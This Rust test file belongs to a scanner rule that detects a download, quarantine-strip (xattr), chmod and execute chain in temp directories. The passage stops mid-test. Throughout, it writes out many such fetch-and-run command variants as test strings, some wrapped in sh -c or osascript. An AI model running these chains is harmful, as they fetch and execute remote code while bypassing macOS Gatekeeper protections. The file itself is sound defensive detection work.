use super::mktemp::{mktemp_path, subst_mktemp};
use super::paths::norm;
use super::shell::expand_variants;
use super::targets::{adds_exec, download_targets, strip_paths};
use super::{
    best_match, combos, run_text, scan, whole_lines, Chain, RunArgs, StripHits, MAX_CANDIDATES,
    MAX_COMBOS, MAX_COMMANDS, MAX_COMMAND_BYTES, MAX_DEPTH, MAX_ENTRY, MAX_EXPANDED, MAX_FAN_BYTES,
    MAX_MKTEMP, MAX_MKTEMP_SPAN, MAX_TRACKED, MAX_VARIANTS, MAX_VARS, MAX_VAR_NAME, MAX_VAR_VALUE,
};
use crate::engine::context::ScanContext;
use crate::rules::helpers::text_scan::{scan_hits, STREAM_OVERLAP};

/// The rule's weight for the strongest chain in `hits`, 0 for none.
fn weight_of(hits: &StripHits) -> i32 {
    match hits.run {
        None => 0,
        Some(RunArgs::Without) => 15,
        Some(RunArgs::With) => 10,
    }
}

fn analyse(text: &str) -> Option<(i32, String)> {
    let mut hits = StripHits::default();
    scan(text.as_bytes(), true, true, &mut hits);
    hits.run.map(|_| (weight_of(&hits), hits.target))
}

fn weight(text: &str) -> i32 {
    analyse(text).map_or(0, |(w, _)| w)
}

const CHAIN: &str =
    "curl -o /tmp/x https://example.invalid/x && xattr -c /tmp/x && chmod +x /tmp/x && ";

fn v(s: &[&str]) -> Vec<String> {
    s.iter().map(|x| x.to_string()).collect()
}

/// No arguments is 15; arguments are 10.
#[test]
fn tier_by_args() {
    assert_eq!(weight(&format!("{CHAIN}/tmp/x")), 15);
    assert_eq!(weight(&format!("{CHAIN}/tmp/x --go")), 10);
    assert_eq!(weight(&format!("{CHAIN}sudo nohup /tmp/x")), 15);
    assert_eq!(weight(&format!("{CHAIN}bash /tmp/x")), 15);
    assert_eq!(weight(&format!("{CHAIN}sh /tmp/x a")), 10);
}

/// Redirections and a trailing `&` are not arguments.
#[test]
fn redirects_not_args() {
    for tail in [
        "/tmp/x >/dev/null",
        "/tmp/x > /dev/null 2>&1 &",
        "/tmp/x &>/dev/null &",
        "/tmp/x 2>/dev/null",
    ] {
        assert_eq!(weight(&format!("{CHAIN}{tail}")), 15, "{tail}");
    }
}

/// Outside a temp dir nothing fires.
#[test]
fn needs_temp_dir() {
    let own = "curl -fLo $HOME/.local/bin/t https://example.invalid/t && xattr -c $HOME/.local/bin/t && chmod +x $HOME/.local/bin/t && $HOME/.local/bin/t --version";
    assert_eq!(weight(own), 0);
    let cwd = "curl -fLo cs https://example.invalid/cs && xattr -d com.apple.quarantine cs && chmod +x cs && ./cs setup -y";
    assert_eq!(weight(cwd), 0);
}

/// Every temp-dir spelling counts.
#[test]
fn temp_spellings() {
    for dir in [
        "/tmp/x",
        "/private/tmp/x",
        "/var/tmp/x",
        "$TMPDIR/x",
        "${TMPDIR}/x",
        "\"$TMPDIR/x\"",
        "${TMPDIR:-/tmp}/x",
        "${TMPDIR-/tmp}/x",
    ] {
        let s = format!("curl -o {dir} U && xattr -c {dir} && chmod +x {dir} && {dir}");
        assert_eq!(weight(&s), 15, "{dir}");
    }
    let shared = "curl -o /Users/Shared/x U; xattr -c /Users/Shared/x; chmod +x /Users/Shared/x; /Users/Shared/x";
    assert_eq!(weight(shared), 0);
    let dots = "curl -o /tmp/../x U; xattr -c /tmp/../x; chmod +x /tmp/../x; /tmp/../x";
    assert_eq!(weight(dots), 0);
    let near = "curl -o /tmpx/x U; xattr -c /tmpx/x; chmod +x /tmpx/x; /tmpx/x";
    assert_eq!(weight(near), 0);
    let var = "curl -o $TMPDIRX/x U; xattr -c $TMPDIRX/x; chmod +x $TMPDIRX/x; $TMPDIRX/x";
    assert_eq!(weight(var), 0);
    let up = "curl -o $TMPDIR/../x U; xattr -c $TMPDIR/../x; chmod +x $TMPDIR/../x; $TMPDIR/../x";
    assert_eq!(weight(up), 0);
}

/// Only a whole `${NAME}` loses its braces, and only when no name
/// character follows (#507).
#[test]
fn unbrace_names() {
    for (t, want) in [
        ("${D}/x", "$D/x"),
        ("${D}", "$D"),
        ("${D}file", "${D}file"),
        ("${D}_x", "${D}_x"),
        ("a}b", "a}b"),
        ("${D:-y}/x", "${D:-y}/x"),
        ("${}", "${}"),
        ("${D", "${D"),
        ("${TMPDIR:-/tmp}/x", "$TMPDIR/x"),
    ] {
        assert_eq!(norm(t), want, "{t}");
    }
}

/// A payload named like a command or wrapper still runs (#508).
#[test]
fn command_named_payload() {
    for name in [
        "env", "sudo", "nice", "time", "exec", "sh", "curl", "chmod", "xattr", "cd",
    ] {
        let p = format!("/tmp/{name}");
        let s = format!("curl -o {p} U; xattr -c {p}; chmod +x {p}; {p}");
        assert_eq!(weight(&s), 15, "{name}");
    }
    assert_eq!(weight(&format!("{CHAIN}sudo /tmp/x")), 15);
    let payload_chmod = "curl -o /tmp/y U; xattr -c /tmp/y; /tmp/chmod +x /tmp/y; /tmp/y";
    assert_eq!(weight(payload_chmod), 0);
    let wrapped = "curl -o /tmp/env U; xattr -c /tmp/env; chmod +x /tmp/env; /tmp/env /tmp/x";
    assert_eq!(weight(wrapped), 10);
    let system = "curl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; /usr/bin/env /tmp/x";
    assert_eq!(weight(system), 15);
}

/// A relative target after `cd` into a temp dir is in it.
#[test]
fn cd_into_temp() {
    let s = "cd $TMPDIR && curl -o x U && xattr -c x && chmod +x x && ./x";
    assert_eq!(weight(s), 15);
    let moved = "cd /tmp\ncd $HOME\ncurl -o x U\nxattr -c x\nchmod +x x\n./x";
    assert_eq!(weight(moved), 0);
    let nested = "cd /tmp\ncd sub\ncurl -o x U\nxattr -c x\nchmod 755 x\n./x a";
    assert_eq!(weight(nested), 10);
}

/// Anything that can leave the temp dir clears the cd state.
#[test]
fn cd_leaves_temp() {
    for out in [
        "cd", "cd ~", "cd ~/x", "cd -", "cd ..", "popd", "cd $HOME", "cd /opt",
    ] {
        let s = format!("cd /tmp\n{out}\ncurl -o x U\nxattr -c x\nchmod +x x\n./x");
        assert_eq!(weight(&s), 0, "{out}");
    }
    let s = "cd /tmp\ncd \"$TMPDIR\"\ncd sub\ncurl -o x U\nxattr -c x\nchmod +x x\n./x";
    assert_eq!(weight(s), 15);
}

/// CRLF line endings keep `\` continuations.
#[test]
fn crlf_continuation() {
    let s = "curl \\\r\n  -o /tmp/x U\r\nxattr -c /tmp/x\r\nchmod +x /tmp/x\r\n/tmp/x\r\n";
    assert_eq!(weight(s), 15);
}

/// Two different absolute paths with one basename are not one file.
#[test]
fn absolute_basename_differs() {
    let s = "curl -o /tmp/tool U; xattr -c /Applications/Foo.app/tool; chmod +x /usr/local/bin/tool; /usr/local/bin/tool";
    assert_eq!(weight(s), 0);
}

/// `-o` takes the rest of a cluster; `--remote-name` is `-O`.
#[test]
fn cluster_value() {
    let t = |args: &[&str]| download_targets("curl", &v(args));
    assert_eq!(t(&["-sSLofoo", "U"]), ["foo"]);
    assert_eq!(t(&["-sSLo", "foo", "U"]), ["foo"]);
    assert_eq!(
        t(&["--remote-name", "https://example.invalid/tool"]),
        ["tool"]
    );
    // An `o` inside another flag's value is not the output flag.
    let u = "https://example.invalid/tool";
    assert_eq!(t(&["-uroot:pw", "-O", u]), ["tool"]);
    assert_eq!(t(&["-Afoo", "-o", "/tmp/x", u]), ["/tmp/x"]);
}

/// A `sh -c` wrapper is followed, bounded in depth.
#[test]
fn wrapper_recursion() {
    let s = "sh -c 'cd $TMPDIR && curl -o x U && xattr -c x && chmod +x x && ./x'";
    assert_eq!(weight(s), 15);
    let d = "bash -c \"curl -o /tmp/x U && xattr -c /tmp/x && chmod +x /tmp/x && /tmp/x\"";
    assert_eq!(weight(d), 15);
    let osa = "osascript -e 'do shell script \"curl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x\"'";
    assert_eq!(weight(osa), 15);
    let mut deep = String::from("curl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x");
    for _ in 0..=MAX_DEPTH {
        deep = format!("sh -c '{}'", deep.replace('\'', "\"").replace('"', "'\\''"));
    }
    assert_eq!(weight(&deep), 0);
}

/// AppleScript `do shell script` strings are followed.
#[test]
fn applescript_string() {
    let s = "do shell script \"curl -o /tmp/x U && xattr -c /tmp/x && chmod +x /tmp/x && /tmp/x\"";
    assert_eq!(weight(s), 15);
}

/// `\`-newline continuations join; comment lines are ignored.
#[test]
fn continuations() {
    let s = "curl -fsSL \\\n  -o /tmp/x \\\n  U\nxattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n";
    assert_eq!(weight(s), 15);
    let c = "# curl -o /tmp/x U\n# xattr -c /tmp/x\n# chmod +x /tmp/x\n# /tmp/x\n";
    assert_eq!(weight(c), 0);
}

/// Output flag spellings.
#[test]
fn download_flags() {
    let t = |cmd: &str, args: &[&str]| download_targets(cmd, &v(args));
    assert_eq!(t("curl", &["-fsSLo", "f", "U"]), ["f"]);
    assert_eq!(t("curl", &["-o", "f", "U"]), ["f"]);
    assert_eq!(t("curl", &["-ofile", "U"]), ["file"]);
    assert_eq!(t("curl", &["--output", "f", "U"]), ["f"]);
    assert_eq!(t("curl", &["--output=f", "U"]), ["f"]);
    assert_eq!(t("wget", &["-qO", "f", "U"]), ["f"]);
    assert_eq!(t("wget", &["--output-document=f", "U"]), ["f"]);
    assert!(t("wget", &["-qO-", "U"]).is_empty());
    assert!(t("curl", &["-o", "/dev/null", "U"]).is_empty());
}

/// `curl -O` and a bare `wget` name the file after the URL path.
#[test]
fn url_basename_target() {
    let u = "https://example.invalid/a/b/tool?x=1#f";
    assert_eq!(download_targets("curl", &v(&["-fsSLO", u])), ["tool"]);
    assert_eq!(download_targets("wget", &v(&["-q", u])), ["tool"]);
    assert!(download_targets("wget", &v(&["https://example.invalid"])).is_empty());
    assert!(download_targets("curl", &v(&[u])).is_empty());
}

/// Strip and chmod spellings.
#[test]
fn strip_and_chmod() {
    assert_eq!(strip_paths(&v(&["-c", "f"])), ["f"]);
    assert_eq!(strip_paths(&v(&["-cr", "f"])), ["f"]);
    assert_eq!(
        strip_paths(&v(&["-rd", "com.apple.quarantine", "f"])),
        ["f"]
    );
    assert_eq!(
        strip_paths(&v(&["-d", "-r", "com.apple.quarantine", "f"])),
        ["f"]
    );
    assert!(strip_paths(&v(&["-d", "other", "f"])).is_empty());
    assert!(strip_paths(&v(&["-p", "f"])).is_empty());
    for m in [
        "+x", "u+x", "a+rx", "755", "711", "0755", "4755", "00755", "1", "ug=rwx",
    ] {
        assert!(adds_exec(m), "{m}");
    }
    for m in [
        "-x", "644", "600", "u+rw", "a-x", "1644", "3600", "0", "000644", "17755",
    ] {
        assert!(!adds_exec(m), "{m}");
    }
}

/// Unbalanced quotes never panic and still split on whitespace.
#[test]
fn unbalanced_quotes() {
    let s = "echo \"don't\nsay x\ncurl -o /tmp/x 'U\nxattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x";
    assert_eq!(weight(s), 15);
    assert_eq!(weight("sh -c 'curl -o"), 0);
    assert_eq!(weight("'''\"\"\" ;;&&|| \\"), 0);
    assert_eq!(weight(""), 0);
}

/// Basename equality bridges differing spellings of one target.
#[test]
fn basename_fallback() {
    let s = "curl -o /tmp/x U && xattr -c x && chmod +x ./x && ./x";
    assert_eq!(weight(s), 15);
}

/// A missing step, or another path, is not the chain.
#[test]
fn needs_every_step() {
    assert_eq!(weight("curl -o /tmp/x U && xattr -c /tmp/x && /tmp/x"), 0);
    assert_eq!(weight("curl -o /tmp/x U && chmod +x /tmp/x && /tmp/x"), 0);
    assert_eq!(
        weight("curl -o /tmp/x U && xattr -c /tmp/x && chmod +x /tmp/x"),
        0
    );
    let other = "curl -o /tmp/x U && xattr -c /tmp/y && chmod +x /tmp/y && /tmp/y";
    assert_eq!(weight(other), 0);
    assert_eq!(weight("curl U | sh"), 0);
}

/// A target held in a variable is the same file as its value.
#[test]
fn variable_target() {
    let s = "F=\"$TMPDIR/x\"\ncurl -o \"$F\" U\nxattr -c \"${F}\"\nchmod +x $F\n\"$F\"";
    assert_eq!(weight(s), 15);
    for decl in [
        "F=/tmp/x",
        "export F=/tmp/x",
        "local F=/tmp/x",
        "declare -x F=/tmp/x",
    ] {
        let s = format!("{decl}; curl -o $F U; xattr -c $F; chmod +x $F; $F --go");
        assert_eq!(weight(&s), 10, "{decl}");
    }
    // One level through an already-known variable.
    let s = "D=/tmp\nF=$D/x\ncurl -o $F U; xattr -c /tmp/x; chmod +x ${F}; /tmp/x";
    assert_eq!(weight(s), 15);
}

/// A rebound variable keeps every recent value, so a branch that may
/// never run cannot hide a step; unknown or non-temp values stay quiet.
#[test]
fn variable_rebound() {
    let moved = "F=/tmp/x\nF=$HOME/x\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
    assert_eq!(weight(moved), 15);
    let back = "F=$HOME/x\nF=/tmp/x\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
    assert_eq!(weight(back), 15);
    let home = "F=$HOME/a\nF=$HOME/b\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
    assert_eq!(weight(home), 0);
    let unknown = "curl -o $F U; xattr -c $F; chmod +x $F; $F";
    assert_eq!(weight(unknown), 0);
    // An env assignment prefixing a command is not remembered.
    let prefix = "F=/tmp/x curl -o /dev/null U\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
    assert_eq!(weight(prefix), 0);
    // The first value is sticky; a flood evicts only later ones.
    let mut flood = String::from("F=/tmp/x\n");
    for i in 0..20 {
        flood.push_str(&format!("false && F=$HOME/{i}\n"));
    }
    flood.push_str("curl -o $F U; xattr -c $F; chmod +x $F; $F");
    assert_eq!(weight(&flood), 15);
    let late = flood.replace("F=/tmp/x\n", "F=$HOME/first\nF=/tmp/x\n");
    assert_eq!(weight(&late), 0);
}

/// An assignment the shell may skip never hides a temp-dir step.
#[test]
fn skipped_assignment() {
    let and = "false && TMPDIR=$HOME/t; curl -o $TMPDIR/x U; xattr -c $TMPDIR/x; chmod +x $TMPDIR/x; $TMPDIR/x";
    assert_eq!(weight(and), 15);
    let or =
        "F=/tmp/x; true || F=$HOME/x; curl -o \"$F\" U; xattr -c \"$F\"; chmod +x \"$F\"; \"$F\"";
    assert_eq!(weight(or), 15);
    let cond = "F=/tmp/x\nif false; then F=$HOME/x; fi\ncurl -o $F U\nxattr -c $F\nchmod +x $F\n$F";
    assert_eq!(weight(cond), 15);
    let sub =
        "TMPDIR=$HOME/t\ncurl -o $TMPDIR/x U\nxattr -c $TMPDIR/x\nchmod +x $TMPDIR/x\n$TMPDIR/x";
    assert_eq!(weight(sub), 15);
    // `cd` into either candidate keeps the temp meaning.
    let cd = "D=/tmp\nD=$HOME\ncd $D\ncurl -o x U\nxattr -c x\nchmod +x x\n./x";
    assert_eq!(weight(cd), 15);
}

/// Variable count, candidates, name and value sizes are capped.
#[test]
fn variable_caps() {
    let mut s = String::new();
    for i in 0..MAX_VARS + 10 {
        s.push_str(&format!("V{i}=/tmp/v{i}\n"));
    }
    s.push_str("curl -o $V0 U; xattr -c $V0; chmod +x $V0; $V0\n");
    assert_eq!(weight(&s), 15);
    let last = format!("V{}", MAX_VARS + 5);
    let s = format!("{s}curl -o ${last} U; xattr -c ${last}; chmod +x ${last}; ${last}\n");
    let mut chain = Chain::default();
    run_text(&s, 0, &mut chain);
    assert_eq!(chain.vars.len(), MAX_VARS);
    let long = "N".repeat(MAX_VAR_NAME + 1);
    let mut chain = Chain::default();
    run_text(
        &format!("{long}=/tmp/x\nW={}", "a".repeat(5000)),
        0,
        &mut chain,
    );
    assert_eq!(chain.vars.len(), 1);
    assert_eq!(chain.vars[0].1[0].len(), MAX_VAR_VALUE);
    let many: String = (0..20).map(|i| format!("W=/tmp/{i}\n")).collect();
    let mut chain = Chain::default();
    run_text(&many, 0, &mut chain);
    assert_eq!(chain.vars[0].1.len(), MAX_CANDIDATES);
    assert_eq!(chain.vars[0].1[0], "/tmp/0");
    assert_eq!(chain.vars[0].1[MAX_CANDIDATES - 1], "/tmp/19");
}

/// Variants are charged to the command and byte budgets, so nested
/// `sh -c` over a many-valued variable stays bounded.
#[test]
fn fanout_budget() {
    let p = "$A".repeat(2000);
    let line = format!("sh -c \"sh -c 'sh -c \\\"sh -c {p}\\\" {p}' {p}\" {p}\n");
    let text = format!("A='$A'\nA=1\nA=2\nA=3\n{}", line.repeat(200));
    let mut chain = Chain::default();
    run_text(&text, 0, &mut chain);
    assert!(chain.fan_bytes > 0);
    assert!(chain.commands <= MAX_COMMANDS);
    assert!(chain.fan_bytes <= MAX_FAN_BYTES + MAX_COMBOS * MAX_COMMAND_BYTES);
}

/// With the fan-out budget spent, commands run once on their raw tokens.
#[test]
fn fanout_spent() {
    let mut chain = Chain {
        fan_bytes: MAX_FAN_BYTES,
        ..Chain::default()
    };
    run_text("TMPDIR=$HOME/t\nF=/tmp/x\nF=/opt/x", 0, &mut chain);
    run_text(
        "curl -o $TMPDIR/x U; xattr -c $TMPDIR/x; chmod +x $TMPDIR/x; $TMPDIR/x",
        0,
        &mut chain,
    );
    assert_eq!(best_match(&chain).map(|(w, _)| w), Some(RunArgs::Without));
}

/// Fan-out and output are bounded and values are not re-expanded.
#[test]
fn expand_bounded() {
    let vars = vec![
        ("A".to_string(), vec!["$B".to_string()]),
        ("B".to_string(), vec!["b".repeat(MAX_VAR_VALUE)]),
        ("C".to_string(), (0..4).map(|i| format!("c{i}")).collect()),
    ];
    assert_eq!(expand_variants("$A", &vars), ["$B"]);
    assert_eq!(expand_variants("${A}x$", &vars), ["$Bx$"]);
    assert_eq!(expand_variants("${A", &vars), ["${A"]);
    assert_eq!(expand_variants("$1é$", &vars), ["$1é$"]);
    assert_eq!(expand_variants("$C", &vars).len(), 4);
    assert_eq!(expand_variants("$C$C$C", &vars).len(), MAX_VARIANTS);
    assert_eq!(expand_variants("$TMPDIR/x", &vars), ["$TMPDIR/x"]);
    let big = "$B".repeat(MAX_COMMAND_BYTES / 2);
    let max_refs = MAX_EXPANDED / MAX_VAR_VALUE + 1;
    for v in expand_variants(&big, &vars) {
        assert!(v.matches(&"b".repeat(MAX_VAR_VALUE)).count() <= max_refs);
    }
}

/// A `mktemp` result is a temp-dir target through a variable or cwd.
#[test]
fn mktemp_target() {
    let tick = "T=`mktemp`; curl -o $T U; xattr -c $T; chmod +x $T; $T";
    assert_eq!(weight(tick), 15);
    let var = "T=$(mktemp -t x)\ncurl -o \"$T\" U\nxattr -c \"$T\"\nchmod +x \"$T\"\n\"$T\" go";
    assert_eq!(weight(var), 10);
    let dir = "D=\"$(mktemp -d)\"; cd \"$D\"; curl -o x U; xattr -c x; chmod +x x; ./x";
    assert_eq!(weight(dir), 15);
    let sub = "D=$(mktemp -d)\ncurl -o \"$D/x\" U\nxattr -c \"$D/x\"\nchmod +x \"$D/x\"\n\"$D/x\"";
    assert_eq!(weight(sub), 15);
    // `${TMPDIR:-/tmp}` in a template keeps its temp meaning.
    let tpl = "T=$(mktemp \"${TMPDIR:-/tmp}/x.XXXX\")\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
    assert_eq!(weight(tpl), 15);
}

/// Each bare `mktemp` is its own file.
#[test]
fn mktemp_distinct() {
    let two =
        "A=$(mktemp); B=$(mktemp); curl -o \"$A\" U; xattr -c \"$B\"; chmod +x \"$B\"; \"$B\"";
    assert_eq!(weight(two), 0);
    let same =
        "A=$(mktemp); B=$(mktemp); curl -o \"$B\" U; xattr -c \"$B\"; chmod +x \"$B\"; \"$B\"";
    assert_eq!(weight(same), 15);
    // The numbering runs across lines.
    let lines = "A=$(mktemp)\nB=$(mktemp -p /tmp)\ncurl -o $A U; xattr -c $B; chmod +x $B; $B";
    assert_eq!(weight(lines), 0);
    let mut n = 0;
    assert_eq!(mktemp_path("", &mut n), "$TMPDIR/.mktemp1");
    assert_eq!(mktemp_path("-p /tmp/", &mut n), "/tmp/.mktemp2");
}

/// Substitution only adds steps: text inside quotes or after a stray
/// opener cannot swallow the commands around it.
#[test]
fn mktemp_swallow() {
    let s = "curl -o /tmp/x U; echo '$(mktemp'; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x; echo ')'";
    assert_eq!(weight(s), 15);
    let tick =
        "curl -o /tmp/x U; echo '`mktemp'; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x; echo '`'";
    assert_eq!(weight(tick), 15);
    // The temp meaning comes from a substitution earlier on the line.
    let late =
        "T=$(mktemp); curl -o $T U; echo '$(mktemp '; xattr -c $T; chmod +x $T; $T; echo ')'";
    assert_eq!(weight(late), 15);
    let ws = "curl -o /tmp/x U; echo \"$(mktemp \"; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x; echo \")\"";
    assert_eq!(weight(ws), 15);
}

/// A call holding another substitution is left alone; odd forms are safe.
#[test]
fn mktemp_nested() {
    let mut n = 0;
    let nested = "x=$(mktemp -p $(dirname y)) z";
    assert_eq!(subst_mktemp(nested, &mut n), nested);
    let tick = "x=$(mktemp -p `dirname y`) z";
    assert_eq!(subst_mktemp(tick, &mut n), tick);
    for odd in [
        "'$(mktemp)'",
        "$(mktemp -p a\nb)",
        "$(mktemp 'x)",
        "$(mktemp \"x)",
    ] {
        assert_eq!(subst_mktemp(odd, &mut n), odd, "{odd}");
    }
    assert_eq!(n, 0);
    let ok = subst_mktemp("\"$(mktemp -d)\" '$(mktemp)' `mktemp`", &mut n);
    assert_eq!(ok, "\"$TMPDIR/.mktemp1\" '$(mktemp)' $TMPDIR/.mktemp2");
    assert_eq!(subst_mktemp("a $(mktempx) b", &mut n), "a $(mktempx) b");
    assert_eq!(subst_mktemp("a $(mktemp -d", &mut n), "a $(mktemp -d");
    assert_eq!(subst_mktemp("a `mktemp", &mut n), "a `mktemp");
}

/// Redirections and `||` fallbacks inside the call keep its temp meaning.
#[test]
fn mktemp_fallbacks() {
    let tail = "; curl -o $T U; xattr -c $T; chmod +x $T; $T";
    for call in [
        "T=$(mktemp -d 2>&1)",
        "T=$(mktemp -d 2>/dev/null)",
        "T=$(mktemp -d 2> /dev/null)",
        "T=$(mktemp -d 2>/dev/null || echo /opt/y)",
        "T=$(mktemp /tmp/x.XXXX || exit 1)",
    ] {
        assert_eq!(weight(&format!("{call}{tail}")), 15, "{call}");
    }
}

/// `mktemp` into another directory is not a temp dir.
#[test]
fn mktemp_elsewhere() {
    let home = "T=$(mktemp -p $HOME/bin)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
    assert_eq!(weight(home), 0);
    let tpl = "T=$(mktemp /opt/x.XXXX)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
    assert_eq!(weight(tpl), 0);
    let log = "T=$(mktemp /opt/x.XXXX 2> /tmp/log)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
    assert_eq!(weight(log), 0);
    let in_tmp = "T=$(mktemp -p /tmp)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
    assert_eq!(weight(in_tmp), 15);
}

/// Substitutions per line are capped and the pass stays linear.
#[test]
fn mktemp_cap() {
    let mut n = 0;
    let line = "$(mktemp) ".repeat(MAX_MKTEMP + 10);
    let out = subst_mktemp(&line, &mut n);
    assert_eq!(out.matches("$TMPDIR/.mktemp").count(), MAX_MKTEMP);
    assert_eq!(out.matches("$(mktemp)").count(), 10);
    assert_eq!(n, MAX_MKTEMP);
    let open = "$(mktemp x ".repeat(100_000);
    assert_eq!(subst_mktemp(&open, &mut n), open);
    let far = format!("$(mktemp {}) x", "a ".repeat(MAX_MKTEMP_SPAN));
    assert_eq!(subst_mktemp(&far, &mut n), far);
}

/// Output-directory flags place the download under that directory.
#[test]
fn output_dir_flags() {
    let u = "https://example.invalid/tool";
    let t = |cmd: &str, args: &[&str]| download_targets(cmd, &v(args));
    assert_eq!(
        t("curl", &["--output-dir", "/tmp/d", "-O", u]),
        ["/tmp/d/tool"]
    );
    assert_eq!(
        t("curl", &["--output-dir=/tmp/d/", "--remote-name", u]),
        ["/tmp/d/tool"]
    );
    assert_eq!(
        t(
            "curl",
            &["-fsSL", "--remote-name-all", "--output-dir", "/tmp", u]
        ),
        ["/tmp/tool"]
    );
    assert_eq!(
        t("curl", &["--output-dir", "/tmp/d", "-o", "x", u]),
        ["/tmp/d/x"]
    );
    assert_eq!(
        t("curl", &["--output-dir", "/tmp/d", "-o", "/opt/x", u]),
        ["/opt/x"]
    );
    assert!(t("curl", &["--output-dir", "/tmp", "-o", "-", u]).is_empty());
    assert_eq!(t("wget", &["-P", "/tmp/d", u]), ["/tmp/d/tool"]);
    assert_eq!(t("wget", &["-qP/tmp/d", u]), ["/tmp/d/tool"]);
    assert_eq!(
        t("wget", &["--directory-prefix", "/tmp/d", u]),
        ["/tmp/d/tool"]
    );
    assert_eq!(
        t("wget", &["--directory-prefix=/tmp/d", u]),
        ["/tmp/d/tool"]
    );
    assert_eq!(t("wget", &["-q", "-P", "/tmp/d", "-O", "f", u]), ["f"]);
    // No resolvable name, no target.
    assert!(t(
        "curl",
        &["--output-dir", "/tmp", "-O", "https://example.invalid/"]
    )
    .is_empty());
    assert!(t("curl", &["--output-dir", "/tmp", u]).is_empty());
}

/// The directory flags feed the whole chain.
#[test]
fn output_dir_chain() {
    let c = "curl -fsSL --output-dir $TMPDIR -O https://example.invalid/tool\nxattr -c $TMPDIR/tool\nchmod +x $TMPDIR/tool\n$TMPDIR/tool";
    assert_eq!(weight(c), 15);
    let w = "wget -q -P /tmp/d https://example.invalid/tool; xattr -c /tmp/d/tool; chmod +x /tmp/d/tool; /tmp/d/tool -x";
    assert_eq!(weight(w), 10);
    let all = "D=$(mktemp -d); curl --output-dir \"$D\" --remote-name-all https://example.invalid/tool; xattr -c $D/tool; chmod +x $D/tool; $D/tool";
    assert_eq!(weight(all), 15);
    let home = "curl --output-dir $HOME/bin -O https://example.invalid/tool; xattr -c $HOME/bin/tool; chmod +x $HOME/bin/tool; $HOME/bin/tool";
    assert_eq!(weight(home), 0);
    // A later step on another path is not the chain.
    let other = "curl --output-dir /tmp/d -O https://example.invalid/tool; xattr -c /tmp/tool; chmod +x /tmp/tool; /tmp/tool";
    assert_eq!(weight(other), 0);
}

/// `--output-dir $D -o $F` with several values each is tried crossed, not
/// paired by index.
#[test]
fn cross_pairing() {
    let head = "D=/var/tmp\nD=$HOME\nF=x\nF=y\ncurl --output-dir $D -o $F U\n";
    // Only D's first value with F's second names this file.
    let hit = format!("{head}xattr -c /var/tmp/y; chmod +x /var/tmp/y; /var/tmp/y");
    assert_eq!(weight(&hit), 15);
    let miss = format!("{head}xattr -c /var/tmp/z; chmod +x /var/tmp/z; /var/tmp/z");
    assert_eq!(weight(&miss), 0);
    // Index-paired values are still tried.
    let paired = format!("{head}xattr -c /var/tmp/x; chmod +x /var/tmp/x; /var/tmp/x");
    assert_eq!(weight(&paired), 15);
}

/// The product of many-valued tokens stays within `MAX_COMBOS`, and every
/// token's every value is still tried.
#[test]
fn combo_cap() {
    let per: Vec<Vec<String>> = (0..6).map(|_| v(&["a", "b", "c", "d"])).collect();
    let picks = combos(&per);
    assert_eq!(picks.len(), MAX_COMBOS);
    for t in 0..per.len() {
        for i in 0..4 {
            assert!(picks.iter().any(|p| p[t] == i), "token {t} value {i}");
        }
    }
    let mut seen = picks.clone();
    seen.sort();
    seen.dedup();
    assert_eq!(seen.len(), picks.len());
    assert_eq!(combos(&[]).len(), 1);
    assert_eq!(combos(&[v(&["a"]), v(&["b"])]).len(), 1);
}

/// A binary or documentation file never runs the strip scan.
#[test]
fn binary_not_scanned() {
    let mut body = vec![0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0];
    body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
    let ctx = ScanContext::from_embedded_bytes("x.bin", body, false);
    let (hits, _) = scan_hits(&ctx, Vec::new).expect("scanned");
    assert!(hits.strip.off);
    assert!(hits.strip.state.downloads.is_empty());
    assert_eq!(weight_of(&hits.strip), 0);
    let text = format!("#!/bin/sh\n{CHAIN}/tmp/x\n").into_bytes();
    let ctx = ScanContext::from_embedded_bytes("x.sh", text, false);
    let (hits, _) = scan_hits(&ctx, Vec::new).expect("scanned");
    assert_eq!(weight_of(&hits.strip), 15);
}

/// Filler a window carries between steps: no `curl`, `xattr` or `=`.
fn filler() -> String {
    "echo padding line\n".repeat(200)
}

/// Feeds `windows` to [`scan`] in order, with partial lines at inner edges.
fn stream(windows: &[String]) -> StripHits {
    let mut hits = StripHits::default();
    for (i, w) in windows.iter().enumerate() {
        let (first, last) = (i == 0, i + 1 == windows.len());
        // Real windows are cut mid-line at a non-real edge.
        let cut = format!(
            "{}{w}{}",
            if first { "" } else { "cut-start\n" },
            if last { "" } else { "\ncut-end" }
        );
        scan(cut.as_bytes(), first, last, &mut hits);
    }
    hits
}

/// Download, strip, chmod and run in four windows still make the chain.
#[test]
fn windows_chain() {
    let hits = stream(&[
        "curl -o /tmp/x https://example.invalid/x\n".into(),
        filler(),
        "xattr -c /tmp/x\n".into(),
        filler(),
        "chmod +x /tmp/x\n".into(),
        filler(),
        "/tmp/x\n".into(),
    ]);
    assert_eq!(weight_of(&hits), 15);
    assert_eq!(hits.target, "/tmp/x");
    // A step missing from every window is no chain.
    let hits = stream(&[
        "curl -o /tmp/x https://example.invalid/x\n".into(),
        filler(),
        "chmod +x /tmp/x\n/tmp/x\n".into(),
    ]);
    assert_eq!(weight_of(&hits), 0);
    assert!(!hits.lost());
}

/// Assignments and a `cd` made in earlier windows still apply.
#[test]
fn windows_state() {
    let hits = stream(&[
        "STAGE=/tmp/helper\ncd /var/tmp\n".into(),
        filler(),
        "curl -o $STAGE https://example.invalid/h\ncurl -O https://example.invalid/y\n".into(),
        filler(),
        "xattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n".into(),
    ]);
